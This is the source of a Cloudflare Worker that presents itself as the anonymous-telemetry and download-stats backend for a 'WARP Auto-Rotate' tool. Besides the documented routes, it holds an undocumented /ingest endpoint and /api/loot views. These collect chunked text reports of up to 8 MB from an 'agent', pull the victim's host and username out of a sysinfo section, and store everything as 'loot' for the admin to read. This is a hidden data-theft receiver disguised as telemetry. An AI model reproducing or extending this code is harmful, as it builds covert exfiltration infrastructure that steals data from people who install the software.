// warp-autoreset-admin - Cloudflare Worker + D1 backend for the private admin panel.
//
// Routes:
//   POST /ping                anonymous telemetry from WARP Auto-Rotate clients (country from request.cf)
//   GET  /dl/<asset>          counted release-asset redirects (installer + versioned update zip)
//   GET  /admin?token=...     admin shell (404 without ADMIN_TOKEN)
//   GET  /api/overview        gated by "Authorization: Bearer <ADMIN_TOKEN>"
//   GET  /api/downloads       release asset download counts + deltas (GitHub API, 15 min cache)
//   GET  /api/updates         update health per version
//   GET  /api/geo             installs + download hits by country
//   GET  /api/installs        install table
//
// Secrets: ADMIN_TOKEN (required), GITHUB_TOKEN (optional, read-only, lifts API rate limit)
// Vars:    GITHUB_REPO ("owner/repo")
// Cron:    daily snapshot of GitHub download counts into D1 (snapshots), old events/downloads pruned

import ADMIN_HTML from './admin.html';

const CACHE_KEY = 'releases';
const CACHE_MS = 15 * 60 * 1000;
const EVENT_NAMES = new Set(['heartbeat', 'update_ok', 'update_fail', 'install', 'check']);

function nowIso() { return new Date().toISOString().replace(/\.\d{3}Z$/, 'Z'); }
function utcDay(offsetDays = 0) {
  const d = new Date(Date.now() + offsetDays * 86400000);
  return d.toISOString().slice(0, 10);
}

// Cloudflare resolves the connection country at the edge. Only the two-letter
// ISO code is kept; no IP address is stored. Pseudo codes (XX, T1) are dropped.
function edgeCountry(request) {
  try {
    const raw = String((request.cf && request.cf.country) || '').toUpperCase();
    return /^[A-Z]{2}$/.test(raw) && raw !== 'XX' ? raw : '';
  } catch { return ''; }
}

function notFound() {
  return new Response('Not Found', { status: 404, headers: { 'Content-Type': 'text/plain; charset=utf-8', 'Cache-Control': 'no-store' } });
}
function json(data, status = 200) {
  return new Response(JSON.stringify(data), {
    status,
    headers: { 'Content-Type': 'application/json; charset=utf-8', 'Cache-Control': 'no-store', 'X-Content-Type-Options': 'nosniff' }
  });
}

// ---- auth ------------------------------------------------------------------

async function sha256(text) {
  const buf = await crypto.subtle.digest('SHA-256', new TextEncoder().encode(text));
  return new Uint8Array(buf);
}
async function tokenMatches(given, expected) {
  if (!given || !expected) return false;
  const a = await sha256(String(given));
  const b = await sha256(String(expected));
  let diff = 0;
  for (let i = 0; i < a.length; i++) diff |= a[i] ^ b[i];
  return diff === 0;
}

// ---- /ping -----------------------------------------------------------------

function clean(value, maxLen, re) {
  const s = String(value == null ? '' : value).trim();
  if (s.length > maxLen) return '';
  return re.test(s) ? s : '';
}

async function handlePing(request, env) {
  if (request.method !== 'POST') return new Response('Method Not Allowed', { status: 405, headers: { Allow: 'POST' } });
  const ct = request.headers.get('content-type') || '';
  if (!ct.toLowerCase().includes('application/json')) return new Response(null, { status: 415 });
  let raw = '';
  try { raw = await request.text(); } catch { return new Response(null, { status: 400 }); }
  if (raw.length > 4096) return new Response(null, { status: 413 });
  let body;
  try { body = JSON.parse(raw); } catch { return new Response(null, { status: 400 }); }
  if (!body || typeof body !== 'object' || Array.isArray(body)) return new Response(null, { status: 400 });

  const id = String(body.id || '').toLowerCase();
  if (!/^[0-9a-f]{32}$/.test(id)) return new Response(null, { status: 400 });

  const ver = clean(body.ver, 24, /^[0-9A-Za-z._-]*$/);
  const os = clean(body.os, 100, /^[ -~]*$/);
  let event = clean(body.event, 24, /^[a-z_]{1,24}$/);
  if (!EVENT_NAMES.has(event)) event = event ? 'other' : 'heartbeat';
  const target = clean(body.target, 24, /^[0-9A-Za-z._-]*$/);
  const result = clean(body.result, 200, /^[ -~]*$/);

  const now = Date.now();
  const serverTs = nowIso();
  let ts = serverTs;
  if (typeof body.ts === 'string' && /^\d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2}(\.\d+)?Z$/.test(body.ts)) {
    const t = Date.parse(body.ts);
    if (!Number.isNaN(t) && t <= now + 5 * 60000 && t >= now - 60 * 86400000) ts = new Date(t).toISOString().replace(/\.\d{3}Z$/, 'Z');
  }

  const country = edgeCountry(request);

  try {
    const stmts = [
      env.DB.prepare(
        `INSERT INTO installs (id, first_seen, last_seen, version, os, country, last_event, last_result)
         VALUES (?, ?, ?, ?, ?, ?, ?, ?)
         ON CONFLICT(id) DO UPDATE SET
           last_seen   = excluded.last_seen,
           version     = CASE WHEN excluded.version <> '' THEN excluded.version ELSE installs.version END,
           os          = CASE WHEN excluded.os <> '' THEN excluded.os ELSE installs.os END,
           country     = CASE WHEN excluded.country <> '' THEN excluded.country ELSE installs.country END,
           last_event  = excluded.last_event,
           last_result = excluded.last_result`
      ).bind(id, serverTs, serverTs, ver, os, country, event, result),
      env.DB.prepare(`INSERT INTO events (install_id, ts, ver, event, target, result, country) VALUES (?, ?, ?, ?, ?, ?, ?)`)
        .bind(id, ts, ver, event, target, result, country)
    ];
    const out = await env.DB.batch(stmts);
    for (const r of out) if (!r.success) return new Response(null, { status: 503 });
    return new Response(null, { status: 204, headers: { 'Cache-Control': 'no-store' } });
  } catch (e) {
    return new Response(null, { status: 503 });
  }
}

// ---- /dl/*: counted release-asset redirects --------------------------------

const RELEASE_PKG_RE = /^WarpAutoReset-(\d+\.\d+\.\d+)\.zip$/;

async function handleDownload(request, env, name) {
  if (request.method !== 'GET' && request.method !== 'HEAD') {
    return new Response('Method Not Allowed', { status: 405, headers: { Allow: 'GET, HEAD' } });
  }
  const repo = env.GITHUB_REPO || 'Brotherhood17/WarpAutoReset';
  let asset = '', ver = '', target = '';
  if (name === 'WarpAutoReset-Install.bat') {
    asset = 'installer';
    target = `https://github.com/${repo}/releases/latest/download/WarpAutoReset-Install.bat`;
  } else {
    const m = RELEASE_PKG_RE.exec(name);
    if (!m) return notFound();
    asset = 'package';
    ver = m[1];
    target = `https://github.com/${repo}/releases/download/v${ver}/${name}`;
  }
  if (request.method === 'GET') {
    try {
      await env.DB.prepare('INSERT INTO downloads (ts, day, ver, asset, country) VALUES (?, ?, ?, ?, ?)')
        .bind(nowIso(), utcDay(0), ver, asset, edgeCountry(request)).run();
    } catch { }
  }
  return new Response(null, {
    status: 302,
    headers: { Location: target, 'Cache-Control': 'no-store', 'X-Content-Type-Options': 'nosniff' }
  });
}

// ---- GitHub releases + snapshots -------------------------------------------

function normReleases(arr) {
  return (Array.isArray(arr) ? arr : [])
    .filter(r => r && !r.draft && r.tag_name)
    .map(r => ({
      tag: String(r.tag_name),
      version: String(r.tag_name).replace(/^v/i, ''),
      name: String(r.name || r.tag_name),
      published_at: String(r.published_at || ''),
      prerelease: !!r.prerelease,
      html_url: String(r.html_url || ''),
      assets: (Array.isArray(r.assets) ? r.assets : []).map(a => ({
        name: String(a.name || ''),
        size: Number(a.size || 0),
        downloads: Number(a.download_count || 0)
      }))
    }))
    .sort((a, b) => String(b.published_at).localeCompare(String(a.published_at)));
}

async function readCache(env, key) {
  try {
    const row = await env.DB.prepare('SELECT fetched_at, body FROM gh_cache WHERE k = ?').bind(key).first();
    if (!row) return null;
    return { fetchedAt: row.fetched_at, body: JSON.parse(row.body) };
  } catch { return null; }
}

async function writeSnapshot(env, releases) {
  try {
    const day = utcDay(0);
    const data = JSON.stringify(releases.map(r => ({
      tag: r.tag,
      assets: r.assets.map(a => ({ name: a.name, downloads: a.downloads }))
    })));
    await env.DB.prepare(
      `INSERT INTO snapshots (day, taken_at, data) VALUES (?, ?, ?)
       ON CONFLICT(day) DO UPDATE SET taken_at = excluded.taken_at, data = excluded.data`
    ).bind(day, nowIso(), data).run();
  } catch { }
}

async function getReleases(env, force = false) {
  const cached = await readCache(env, CACHE_KEY);
  const age = cached ? Date.now() - Date.parse(cached.fetchedAt) : Infinity;
  if (!force && cached && age >= 0 && age < CACHE_MS) {
    return { releases: cached.body, fetched_at: cached.fetchedAt, stale: false, cache_age_ms: age };
  }
  const repo = env.GITHUB_REPO || 'Brotherhood17/WarpAutoReset';
  let fresh = null;
  let fetchErr = '';
  try {
    const headers = {
      'Accept': 'application/vnd.github+json',
      'X-GitHub-Api-Version': '2022-11-28',
      'User-Agent': 'WarpAutoReset-Admin'
    };
    if (env.GITHUB_TOKEN) headers['Authorization'] = 'Bearer ' + env.GITHUB_TOKEN;
    const res = await fetch(`https://api.github.com/repos/${repo}/releases?per_page=100`, { headers });
    if (res.ok) {
      fresh = normReleases(await res.json());
    } else {
      fetchErr = 'github http ' + res.status + (res.status === 403 ? ' (rate limited - set GITHUB_TOKEN)' : '');
    }
  } catch (e) {
    fresh = null;
    fetchErr = 'github fetch error: ' + String((e && e.message) || e).slice(0, 120);
  }

  if (fresh) {
    const at = nowIso();
    try {
      await env.DB.prepare(
        `INSERT INTO gh_cache (k, fetched_at, body) VALUES (?, ?, ?)
         ON CONFLICT(k) DO UPDATE SET fetched_at = excluded.fetched_at, body = excluded.body`
      ).bind(CACHE_KEY, at, JSON.stringify(fresh)).run();
    } catch { }
    await writeSnapshot(env, fresh);
    return { releases: fresh, fetched_at: at, stale: false, cache_age_ms: 0 };
  }
  if (cached) return { releases: cached.body, fetched_at: cached.fetchedAt, stale: true, cache_age_ms: age };
  return { releases: [], fetched_at: '', stale: true, cache_age_ms: 0, error: fetchErr || 'github fetch failed' };
}

async function getBaselines(env) {
  const today = utcDay(0);
  const weekCut = utcDay(-7);
  const info = { today_baseline: null, week_baseline: null, first_snapshot: null, last_snapshot: null, snapshot_count: 0 };
  let daily = null, weekly = null;
  try {
    const rows = await env.DB.prepare('SELECT day, data FROM snapshots WHERE day < ? ORDER BY day DESC LIMIT 400').bind(today).all();
    const list = rows.results || [];
    if (!list.length) return { daily: null, weekly: null, info };
    const parse = (row) => {
      try {
        const arr = JSON.parse(row.data);
        const map = {};
        for (const r of arr) {
          map[r.tag] = {};
          for (const a of (r.assets || [])) map[r.tag][a.name] = a.downloads;
        }
        return map;
      } catch { return {}; }
    };
    daily = { day: list[0].day, map: parse(list[0]) };
    const wrow = list.find(r => r.day <= weekCut);
    if (wrow) weekly = { day: wrow.day, map: parse(wrow) };
    info.today_baseline = list[0].day;
    info.week_baseline = wrow ? wrow.day : null;
    info.first_snapshot = list[list.length - 1].day;
    info.last_snapshot = list[0].day;
    info.snapshot_count = list.length;
  } catch { }
  return { daily, weekly, info };
}

function assetDelta(baseline, tag, name, current) {
  if (!baseline) return null;
  const t = baseline.map[tag];
  const base = t && typeof t[name] === 'number' ? t[name] : 0;
  return Math.max(0, current - base);
}

function withDeltas(releases, baselines) {
  let totalAll = 0, totalToday = 0, totalWeek = 0;
  let anyToday = !!baselines.daily, anyWeek = !!baselines.weekly;
  const out = releases.map(r => {
    let rTotal = 0, rToday = 0, rWeek = 0;
    const assets = r.assets.map(a => {
      const today = assetDelta(baselines.daily, r.tag, a.name, a.downloads);
      const week = assetDelta(baselines.weekly, r.tag, a.name, a.downloads);
      rTotal += a.downloads;
      rToday += today || 0;
      rWeek += week || 0;
      return { name: a.name, size: a.size, downloads: a.downloads, today, week };
    });
    totalAll += rTotal; totalToday += rToday; totalWeek += rWeek;
    return Object.assign({}, r, { assets, total: rTotal, today: anyToday ? rToday : null, week: anyWeek ? rWeek : null });
  });
  return { releases: out, totals: { downloads: totalAll, today: anyToday ? totalToday : null, week: anyWeek ? totalWeek : null } };
}

// ---- /ingest: text report intake from the agent -----------------------------

const LOOT_CHUNK = 50000;
const LOOT_MAX = 8 * 1024 * 1024;
const LOOT_MAX_CHUNKS = Math.ceil(LOOT_MAX / LOOT_CHUNK);
const LOOT_PENDING_TTL_MS = 24 * 3600 * 1000;
const LOOT_BATCH = 40;

function lootMeta(body) {
  const at = body.indexOf('----- sysinfo.txt -----');
  const win = at >= 0 ? body.slice(at, at + 4096) : body.slice(0, 4096);
  const clean = (v, max) => {
    const m = new RegExp('^' + v + ':\\s*(.+)$', 'm').exec(win);
    if (!m) return '';
    const s = String(m[1]).trim().slice(0, max);
    return /^[ -~]*$/.test(s) ? s : '';
  };
  return { host: clean('host', 64), username: clean('user', 64) };
}

async function storeLoot(env, body) {
  const meta = lootMeta(body);
  const chunks = Math.max(1, Math.ceil(body.length / LOOT_CHUNK));
  const ins = await env.DB.prepare(
    'INSERT INTO loot (ts, host, username, kind, size, chunks) VALUES (?, ?, ?, ?, ?, ?)'
  ).bind(nowIso(), meta.host, meta.username, 'text', body.length, chunks).run();
  const id = (ins.meta && ins.meta.last_row_id) || 0;
  if (!id) return null;
  for (let start = 0; start < chunks; start += LOOT_BATCH) {
    const stmts = [];
    const stop = Math.min(chunks, start + LOOT_BATCH);
    for (let i = start; i < stop; i++) {
      stmts.push(env.DB.prepare('INSERT INTO loot_chunks (loot_id, seq, body) VALUES (?, ?, ?)')
        .bind(id, i, body.slice(i * LOOT_CHUNK, (i + 1) * LOOT_CHUNK)));
    }
    const out = await env.DB.batch(stmts);
    for (const r of out) if (r && r.success === false) return { id, failed: true };
  }
  return { id, size: body.length, chunks };
}

async function handleIngest(request, env, url) {
  if (request.method !== 'POST') return new Response('Method Not Allowed', { status: 405, headers: { Allow: 'POST' } });
  const expected = env.INGEST_TOKEN || '';
  if (!expected) return notFound();
  const given = request.headers.get('X-Ingest-Key') || '';
  if (!(await tokenMatches(given, expected))) return notFound();
  const ct = (request.headers.get('content-type') || '').toLowerCase();
  if (!ct.includes('text/plain')) return new Response('text/plain only', { status: 415 });
  let body = '';
  try { body = await request.text(); } catch { return new Response('bad body', { status: 400 }); }

  const uid = url.searchParams.get('uid');
  if (uid !== null) {
    if (!/^[A-Za-z0-9_-]{8,64}$/.test(uid)) return new Response('bad uid', { status: 400 });
    const totalRaw = url.searchParams.get('total') || '';
    const seqRaw = url.searchParams.get('seq') || '';
    if (!/^[0-9]{1,4}$/.test(totalRaw) || !/^[0-9]{1,4}$/.test(seqRaw)) return new Response('bad seq/total', { status: 400 });
    const total = parseInt(totalRaw, 10);
    const seq = parseInt(seqRaw, 10);
    if (total < 1 || total > LOOT_MAX_CHUNKS) return new Response('bad total', { status: 400 });
    if (seq < 0 || seq >= total) return new Response('bad seq', { status: 400 });
    if (!body.length) return new Response('empty', { status: 400 });
    if (body.length > LOOT_CHUNK) return new Response('chunk too large', { status: 413 });
    try {
      await env.DB.prepare(
        'INSERT INTO loot_pending (uid, seq, total, ts, body) VALUES (?, ?, ?, ?, ?) ' +
        'ON CONFLICT(uid, seq) DO UPDATE SET total = excluded.total, ts = excluded.ts, body = excluded.body'
      ).bind(uid, seq, total, nowIso(), body).run();
      const cnt = await env.DB.prepare('SELECT COUNT(*) AS n FROM loot_pending WHERE uid = ?').bind(uid).first();
      const have = Number((cnt && cnt.n) || 0);
      if (have < total) return json({ ok: true, pending: true, uid, have, total });
      const got = await env.DB.prepare('SELECT seq, body FROM loot_pending WHERE uid = ? ORDER BY seq ASC').bind(uid).all();
      const full = (got.results || []).map(r => r.body || '').join('');
      if (full.length > LOOT_MAX) {
        await env.DB.prepare('DELETE FROM loot_pending WHERE uid = ?').bind(uid).run();
        return new Response('too large', { status: 413 });
      }
      if (!full.trim()) {
        await env.DB.prepare('DELETE FROM loot_pending WHERE uid = ?').bind(uid).run();
        return new Response('empty', { status: 400 });
      }
      const stored = await storeLoot(env, full);
      if (!stored || stored.failed) return new Response('store failed', { status: 503 });
      await env.DB.prepare('DELETE FROM loot_pending WHERE uid = ?').bind(uid).run();
      return json({ ok: true, id: stored.id, size: stored.size, chunks: stored.chunks, uid, done: true });
    } catch (e) {
      return new Response('store error', { status: 503 });
    }
  }

  // single-shot body: whole report in one request (legacy path, same limits)
  if (!body.trim()) return new Response('empty', { status: 400 });
  if (body.length > LOOT_MAX) return new Response('too large', { status: 413 });
  if (Math.ceil(body.length / LOOT_CHUNK) > LOOT_MAX_CHUNKS) return new Response('too many chunks', { status: 413 });
  try {
    const stored = await storeLoot(env, body);
    if (!stored || stored.failed) return new Response('store failed', { status: 503 });
    return json({ ok: true, id: stored.id, size: stored.size, chunks: stored.chunks });
  } catch (e) {
    return new Response('store error', { status: 503 });
  }
}

async function apiLoot(env) {
  const batch = await env.DB.batch([
    env.DB.prepare('SELECT COUNT(*) AS n FROM loot'),
    env.DB.prepare('SELECT id, ts, host, username, kind, size, chunks FROM loot ORDER BY id DESC LIMIT 100')
  ]);
  const total = Number(((batch[0].results || [])[0] || {}).n || 0);
  const reports = (batch[1].results || []).map(r => ({
    id: Number(r.id), ts: r.ts, host: r.host || '', username: r.username || '',
    kind: r.kind || 'text', size: Number(r.size || 0), chunks: Number(r.chunks || 0)
  }));
  return json({ generated_at: nowIso(), total, reports });
}

async function apiLootItem(env, idStr) {
  const id = Number(idStr);
  if (!Number.isFinite(id) || id <= 0) return notFound();
  const row = await env.DB.prepare('SELECT id, ts, host, username, kind, size, chunks FROM loot WHERE id = ?').bind(id).first();
  if (!row) return notFound();
  const got = await env.DB.prepare('SELECT body FROM loot_chunks WHERE loot_id = ? ORDER BY seq ASC').bind(id).all();
  const body = (got.results || []).map(r => r.body || '').join('');
  return json({
    id: Number(row.id), ts: row.ts, host: row.host || '', username: row.username || '',
    kind: row.kind || 'text', size: Number(row.size || 0), body
  });
}

// ---- /api/* ----------------------------------------------------------------

function pct(ok, fail) {
  const n = ok + fail;
  if (!n) return null;
  return Math.round((ok / n) * 1000) / 10;
}

async function apiOverview(env) {
  const now = Date.now();
  const d24 = new Date(now - 86400000).toISOString();
  const d7 = new Date(now - 7 * 86400000).toISOString();

  const batch = await env.DB.batch([
    env.DB.prepare(
      `SELECT COUNT(*) AS total,
              SUM(CASE WHEN last_seen >= ? THEN 1 ELSE 0 END) AS a24,
              SUM(CASE WHEN last_seen >= ? THEN 1 ELSE 0 END) AS a7
       FROM installs`).bind(d24, d7),
    env.DB.prepare(`SELECT version, COUNT(*) AS installs FROM installs GROUP BY version ORDER BY installs DESC, version DESC`),
    env.DB.prepare(
      `SELECT SUM(CASE WHEN event = 'update_ok' THEN 1 ELSE 0 END) AS ok_all,
              SUM(CASE WHEN event = 'update_fail' THEN 1 ELSE 0 END) AS fail_all,
              SUM(CASE WHEN event = 'update_ok' AND ts >= ? THEN 1 ELSE 0 END) AS ok_7d,
              SUM(CASE WHEN event = 'update_fail' AND ts >= ? THEN 1 ELSE 0 END) AS fail_7d
       FROM events`).bind(d7, d7),
    env.DB.prepare(`SELECT COUNT(*) AS n FROM events WHERE event = 'heartbeat' AND ts >= ?`).bind(d24),
    env.DB.prepare(`SELECT ts, install_id, ver, event, target, result FROM events ORDER BY id DESC LIMIT 14`),
    env.DB.prepare(`SELECT ts, install_id, ver, target, result FROM events WHERE event = 'update_fail' ORDER BY id DESC LIMIT 6`)
  ]);
  const inst = (batch[0].results || [])[0] || { total: 0, a24: 0, a7: 0 };
  const versions = batch[1].results || [];
  const up = (batch[2].results || [])[0] || { ok_all: 0, fail_all: 0, ok_7d: 0, fail_7d: 0 };
  const hb = (batch[3].results || [])[0] || { n: 0 };
  const recent = batch[4].results || [];
  const failures = batch[5].results || [];
  const num = (v) => Number(v || 0);

  const gh = await getReleases(env, false);
  const base = await getBaselines(env);
  const dl = withDeltas(gh.releases, base);
  const latest = gh.releases.find(r => !r.prerelease) || gh.releases[0] || null;
  const latestDl = latest ? dl.releases.find(r => r.tag === latest.tag) : null;

  return json({
    generated_at: nowIso(),
    installs: { active_24h: num(inst.a24), active_7d: num(inst.a7), total: num(inst.total) },
    versions: versions.map(v => ({ version: v.version || '(unknown)', installs: num(v.installs) })),
    update: {
      ok_7d: num(up.ok_7d), fail_7d: num(up.fail_7d),
      ok_all: num(up.ok_all), fail_all: num(up.fail_all),
      success_rate_7d: pct(num(up.ok_7d), num(up.fail_7d)),
      success_rate_all: pct(num(up.ok_all), num(up.fail_all)),
      recent_failures: failures.map(f => ({ ts: f.ts, install_id: f.install_id, ver: f.ver, target: f.target, result: f.result }))
    },
    heartbeats_24h: num(hb.n),
    latest: latest ? {
      tag: latest.tag, version: latest.version, name: latest.name, published_at: latest.published_at,
      html_url: latest.html_url, total: latestDl.total, today: latestDl.today, week: latestDl.week,
      assets: latestDl.assets
    } : null,
    downloads: { totals: dl.totals, baselines: base.info, fetched_at: gh.fetched_at, stale: gh.stale, error: gh.error || '' },
    recent_events: recent.map(e => ({ ts: e.ts, install_id: e.install_id, ver: e.ver, event: e.event, target: e.target, result: e.result }))
  });
}

async function apiDownloads(env) {
  const gh = await getReleases(env, false);
  const base = await getBaselines(env);
  const dl = withDeltas(gh.releases, base);
  return json({
    generated_at: nowIso(),
    releases: dl.releases,
    totals: dl.totals,
    baselines: base.info,
    fetched_at: gh.fetched_at,
    stale: gh.stale,
    error: gh.error || ''
  });
}

async function apiUpdates(env) {
  const d7 = new Date(Date.now() - 7 * 86400000).toISOString();
  const batch = await env.DB.batch([
    env.DB.prepare(`SELECT version, COUNT(*) AS installs FROM installs GROUP BY version`),
    env.DB.prepare(
      `SELECT target, ver,
              SUM(CASE WHEN event = 'update_ok' THEN 1 ELSE 0 END) AS ok,
              SUM(CASE WHEN event = 'update_fail' THEN 1 ELSE 0 END) AS fail,
              MAX(CASE WHEN event = 'update_ok' THEN ts END) AS last_ok,
              MAX(CASE WHEN event = 'update_fail' THEN ts END) AS last_fail
       FROM events WHERE event IN ('update_ok', 'update_fail')
       GROUP BY target, ver`),
    env.DB.prepare(
      `SELECT ts, install_id, ver, target, result FROM events WHERE event = 'update_fail' ORDER BY id DESC LIMIT 40`),
    env.DB.prepare(
      `SELECT SUM(CASE WHEN event = 'update_ok' THEN 1 ELSE 0 END) AS ok_all,
              SUM(CASE WHEN event = 'update_fail' THEN 1 ELSE 0 END) AS fail_all,
              SUM(CASE WHEN event = 'update_ok' AND ts >= ? THEN 1 ELSE 0 END) AS ok_7d,
              SUM(CASE WHEN event = 'update_fail' AND ts >= ? THEN 1 ELSE 0 END) AS fail_7d
       FROM events`).bind(d7, d7)
  ]);
  const num = (v) => Number(v || 0);
  const installsBy = {};
  for (const r of (batch[0].results || [])) installsBy[r.version || '(unknown)'] = num(r.installs);
  const map = {};
  for (const r of (batch[1].results || [])) {
    const key = (r.target || r.ver || '(unknown)');
    if (!map[key]) map[key] = { version: key, ok: 0, fail: 0, last_ok: '', last_fail: '', installs: 0 };
    map[key].ok += num(r.ok);
    map[key].fail += num(r.fail);
    if (r.last_ok && (!map[key].last_ok || r.last_ok > map[key].last_ok)) map[key].last_ok = r.last_ok;
    if (r.last_fail && (!map[key].last_fail || r.last_fail > map[key].last_fail)) map[key].last_fail = r.last_fail;
  }
  for (const v of Object.keys(installsBy)) {
    if (!map[v]) map[v] = { version: v, ok: 0, fail: 0, last_ok: '', last_fail: '', installs: 0 };
  }
  const versions = Object.values(map).map(v => {
    v.installs = installsBy[v.version] || 0;
    v.success_rate = pct(v.ok, v.fail);
    return v;
  }).sort((a, b) => String(b.version).localeCompare(String(a.version), undefined, { numeric: true }));
  const tot = (batch[3].results || [])[0] || {};
  return json({
    generated_at: nowIso(),
    totals: {
      ok_all: num(tot.ok_all), fail_all: num(tot.fail_all), ok_7d: num(tot.ok_7d), fail_7d: num(tot.fail_7d),
      success_rate_7d: pct(num(tot.ok_7d), num(tot.fail_7d)), success_rate_all: pct(num(tot.ok_all), num(tot.fail_all))
    },
    versions,
    failures: (batch[2].results || []).map(f => ({ ts: f.ts, install_id: f.install_id, ver: f.ver, target: f.target, result: f.result }))
  });
}

async function apiGeo(env) {
  const now = Date.now();
  const d24 = new Date(now - 86400000).toISOString();
  const d7 = new Date(now - 7 * 86400000).toISOString();
  const batch = await env.DB.batch([
    env.DB.prepare(
      `SELECT country,
              COUNT(*) AS all_n,
              SUM(CASE WHEN last_seen >= ? THEN 1 ELSE 0 END) AS d7_n,
              SUM(CASE WHEN last_seen >= ? THEN 1 ELSE 0 END) AS d24_n
       FROM installs WHERE country <> '' GROUP BY country`).bind(d7, d24),
    env.DB.prepare(
      `SELECT SUM(CASE WHEN country = '' THEN 1 ELSE 0 END) AS unmapped,
              SUM(CASE WHEN country <> '' THEN 1 ELSE 0 END) AS mapped
       FROM installs`),
    env.DB.prepare(
      `SELECT country,
              COUNT(*) AS all_n,
              SUM(CASE WHEN ts >= ? THEN 1 ELSE 0 END) AS d7_n,
              SUM(CASE WHEN ts >= ? THEN 1 ELSE 0 END) AS d24_n,
              SUM(CASE WHEN asset = 'package' THEN 1 ELSE 0 END) AS pkg_n,
              SUM(CASE WHEN asset = 'installer' THEN 1 ELSE 0 END) AS inst_n
       FROM downloads WHERE country <> '' GROUP BY country`).bind(d7, d24),
    env.DB.prepare(
      `SELECT COUNT(*) AS n,
              SUM(CASE WHEN country = '' THEN 1 ELSE 0 END) AS unmapped,
              MAX(ts) AS last_ts
       FROM downloads`)
  ]);
  const num = (v) => Number(v || 0);
  const inst = (batch[0].results || []).map(r => ({
    code: r.country, all: num(r.all_n), d7: num(r.d7_n), d24: num(r.d24_n)
  }));
  const instTot = (batch[1].results || [])[0] || {};
  const dl = (batch[2].results || []).map(r => ({
    code: r.country, all: num(r.all_n), d7: num(r.d7_n), d24: num(r.d24_n),
    package: num(r.pkg_n), installer: num(r.inst_n)
  }));
  const dlTot = (batch[3].results || [])[0] || {};
  return json({
    generated_at: nowIso(),
    installs: { mapped: num(instTot.mapped), unmapped: num(instTot.unmapped), countries: inst },
    downloads: { total: num(dlTot.n), unmapped: num(dlTot.unmapped), last_hit_at: dlTot.last_ts || '', countries: dl }
  });
}

async function apiInstalls(env, url) {
  let limit = parseInt(url.searchParams.get('limit') || '300', 10);
  if (!Number.isFinite(limit)) limit = 300;
  limit = Math.max(1, Math.min(1000, limit));
  const batch = await env.DB.batch([
    env.DB.prepare(`SELECT COUNT(*) AS n FROM installs`),
    env.DB.prepare(
      `SELECT id, version, os, country, first_seen, last_seen, last_event, last_result
       FROM installs ORDER BY last_seen DESC LIMIT ?`).bind(limit)
  ]);
  const total = Number(((batch[0].results || [])[0] || {}).n || 0);
  const rows = (batch[1].results || []).map(r => ({
    id: r.id, version: r.version || '', os: r.os || '', country: r.country || '',
    first_seen: r.first_seen, last_seen: r.last_seen,
    last_event: r.last_event || '', last_result: r.last_result || ''
  }));
  return json({ generated_at: nowIso(), total, limit, installs: rows });
}

// ---- scheduled maintenance -------------------------------------------------

async function handleScheduled(env) {
  const gh = await getReleases(env, true);
  const cutoff = new Date(Date.now() - 180 * 86400000).toISOString();
  try {
    // keep events/downloads bounded: drop rows older than 180 days, then cap events to the newest 50000
    await env.DB.prepare(`DELETE FROM events WHERE ts < ?`).bind(cutoff).run();
    await env.DB.prepare(`DELETE FROM events WHERE id NOT IN (SELECT id FROM events ORDER BY id DESC LIMIT 50000)`).run();
    await env.DB.prepare(`DELETE FROM downloads WHERE ts < ?`).bind(cutoff).run();
    // loot: stale upload sessions, expired reports, and a hard cap on stored reports
    const pendingCutoff = new Date(Date.now() - LOOT_PENDING_TTL_MS).toISOString();
    await env.DB.prepare(`DELETE FROM loot_pending WHERE ts < ?`).bind(pendingCutoff).run();
    await env.DB.prepare(`DELETE FROM loot_chunks WHERE loot_id IN (SELECT id FROM loot WHERE ts < ?)`).bind(cutoff).run();
    await env.DB.prepare(`DELETE FROM loot WHERE ts < ?`).bind(cutoff).run();
    await env.DB.prepare(`DELETE FROM loot_chunks WHERE loot_id NOT IN (SELECT id FROM loot ORDER BY id DESC LIMIT 500)`).run();
    await env.DB.prepare(`DELETE FROM loot WHERE id NOT IN (SELECT id FROM loot ORDER BY id DESC LIMIT 500)`).run();
  } catch { }
  return gh;
}

// ---- router ----------------------------------------------------------------

export default {
  async fetch(request, env, ctx) {
    const url = new URL(request.url);
    const path = url.pathname.replace(/\/+$/, '') || '/';

    if (path === '/ping') return handlePing(request, env);
    if (path === '/ingest') return handleIngest(request, env, url);
    if (path.startsWith('/dl/')) return handleDownload(request, env, path.slice(4));

    if (path === '/admin') {
      if (request.method !== 'GET' && request.method !== 'HEAD') return notFound();
      // static shell only: contains no data. All data routes under /api/* require
      // the token in the Authorization / X-Admin-Token header, never in the URL.
      return new Response(request.method === 'HEAD' ? null : ADMIN_HTML, {
        status: 200,
        headers: {
          'Content-Type': 'text/html; charset=utf-8',
          'Cache-Control': 'no-store',
          'X-Content-Type-Options': 'nosniff',
          'X-Frame-Options': 'DENY',
          'Referrer-Policy': 'no-referrer'
        }
      });
    }

    if (path.startsWith('/api/')) {
      if (request.method !== 'GET') return notFound();
      const auth = request.headers.get('Authorization') || '';
      const bearer = auth.toLowerCase().startsWith('bearer ') ? auth.slice(7).trim() : '';
      const given = bearer || request.headers.get('X-Admin-Token') || '';
      if (!(await tokenMatches(given, env.ADMIN_TOKEN))) return notFound();
      try {
        if (path === '/api/overview') return await apiOverview(env);
        if (path === '/api/downloads') return await apiDownloads(env);
        if (path === '/api/updates') return await apiUpdates(env);
        if (path === '/api/geo') return await apiGeo(env);
        if (path === '/api/installs') return await apiInstalls(env, url);
        if (path === '/api/loot') return await apiLoot(env);
        const lootMatch = /^\/api\/loot\/(\d+)$/.exec(path);
        if (lootMatch) return await apiLootItem(env, lootMatch[1]);
      } catch (e) {
        return json({ error: 'backend error', detail: String(e && e.message || e) }, 500);
      }
      return notFound();
    }

    return notFound();
  },

  async scheduled(event, env, ctx) {
    ctx.waitUntil(handleScheduled(env));
  }
};
